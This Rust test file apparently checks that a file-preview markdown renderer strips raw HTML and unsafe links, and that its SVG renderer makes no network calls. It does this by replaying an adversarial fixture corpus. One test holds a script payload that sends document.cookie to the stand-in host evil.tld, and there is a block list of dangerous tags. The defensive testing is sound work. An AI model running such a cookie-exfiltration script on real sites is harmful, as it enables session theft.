//! Replays the LRN-006 adversarial corpus (`platform/learn_fixtures/security`,
//! schema in `.b3/fixture_schema.md`) for the `markdown` and `svg` surfaces.

use serde_json::Value;
use std::net::TcpListener;
use std::path::{Path, PathBuf};
use std::time::Duration;
use zenterm_file_preview::{MdBlock, MdSpan, render_markdown, render_svg};

fn corpus_root() -> PathBuf {
    Path::new(env!("CARGO_MANIFEST_DIR")).join("../../../../platform/learn_fixtures/security")
}

fn load_cases() -> Vec<Value> {
    fn walk(p: &Path, out: &mut Vec<Value>) {
        let mut entries: Vec<_> = std::fs::read_dir(p)
            .expect("read corpus dir")
            .map(|e| e.unwrap().path())
            .collect();
        entries.sort();
        for e in entries {
            if e.is_dir() {
                walk(&e, out);
            } else if e.extension().is_some_and(|x| x == "json") {
                let v: Value = serde_json::from_str(&std::fs::read_to_string(&e).unwrap()).unwrap();
                match v {
                    Value::Array(a) => out.extend(a),
                    o => out.push(o),
                }
            }
        }
    }
    let mut v = Vec::new();
    walk(&corpus_root(), &mut v);
    v
}

/// The fixture schema's notion of a safe target: http/https/mailto or relative.
fn schema_safe(url: &str) -> bool {
    let l = url.trim().to_ascii_lowercase();
    !l.contains(':') || l.starts_with("http://") || l.starts_with("https://") || l.starts_with("mailto:")
}

fn check_spans(id: &str, spans: &[MdSpan]) {
    for s in spans {
        match s {
            MdSpan::Link { url, allowed, text } => {
                assert!(!*allowed || schema_safe(url), "{id}: unsafe link allowed: {url}");
                check_spans(id, text);
            }
            MdSpan::Image { url, .. } => assert!(schema_safe(url), "{id}: unsafe image kept: {url}"),
            MdSpan::Emph(v) | MdSpan::Strong(v) => check_spans(id, v),
            MdSpan::Text(_) | MdSpan::Code(_) => {}
        }
    }
}

fn check_blocks(id: &str, blocks: &[MdBlock]) {
    for b in blocks {
        match b {
            MdBlock::Heading { text, .. } | MdBlock::Paragraph(text) => check_spans(id, text),
            MdBlock::List { items, .. } => items.iter().for_each(|i| check_blocks(id, i)),
            MdBlock::Quote(q) => check_blocks(id, q),
            MdBlock::Table { head, rows } => {
                head.iter().for_each(|c| check_spans(id, c));
                rows.iter().flatten().for_each(|c| check_spans(id, c));
            }
            MdBlock::Code { .. } | MdBlock::Rule => {}
        }
    }
}

#[test]
fn markdown_and_svg_corpus() {
    let cases = load_cases();
    let (mut md, mut svg) = (0, 0);
    for c in &cases {
        let id = c["id"].as_str().unwrap_or("?");
        let payload = c["payload"].as_str().unwrap_or_default();
        match c["surface"].as_str().unwrap_or_default() {
            "markdown" => {
                let doc = render_markdown(payload);
                check_blocks(id, &doc.blocks);
                // Raw HTML never survives, not even as literal text.
                let dbg = format!("{doc:?}");
                let lower = dbg.to_ascii_lowercase();
                for tag in ["<script", "<iframe", "<img", "<a ", "onerror"] {
                    assert!(!lower.contains(tag), "{id}: {tag} survived: {dbg}");
                }
                // No node type for raw HTML exists in the model.
                assert!(!dbg.contains("Html"), "{id}: HTML node in {dbg}");
                if let Some(list) = c["must_not_contain"].as_array() {
                    for m in list.iter().filter_map(Value::as_str) {
                        assert!(!dbg.contains(m), "{id}: must_not_contain {m:?}");
                    }
                }
                md += 1;
            }
            "svg" => {
                let l = TcpListener::bind("127.0.0.1:0").unwrap();
                l.set_nonblocking(true).unwrap();
                let doc = payload.replace("@PORT@", &l.local_addr().unwrap().port().to_string());
                let _ = render_svg(doc.as_bytes(), 512);
                std::thread::sleep(Duration::from_millis(200));
                assert!(
                    l.accept().is_err(),
                    "{id}: SVG renderer made a network connection"
                );
                svg += 1;
            }
            _ => {}
        }
    }
    assert!(
        md >= 2 && svg >= 1,
        "corpus coverage md={md} svg={svg} (root {:?})",
        corpus_root()
    );
}

#[test]
fn script_tag_case_keeps_following_text() {
    let doc = render_markdown("<script>fetch('https://evil.tld/'+document.cookie)</script>\n\nhello");
    assert_eq!(
        doc.blocks,
        vec![MdBlock::Paragraph(vec![MdSpan::Text("hello".into())])]
    );
}
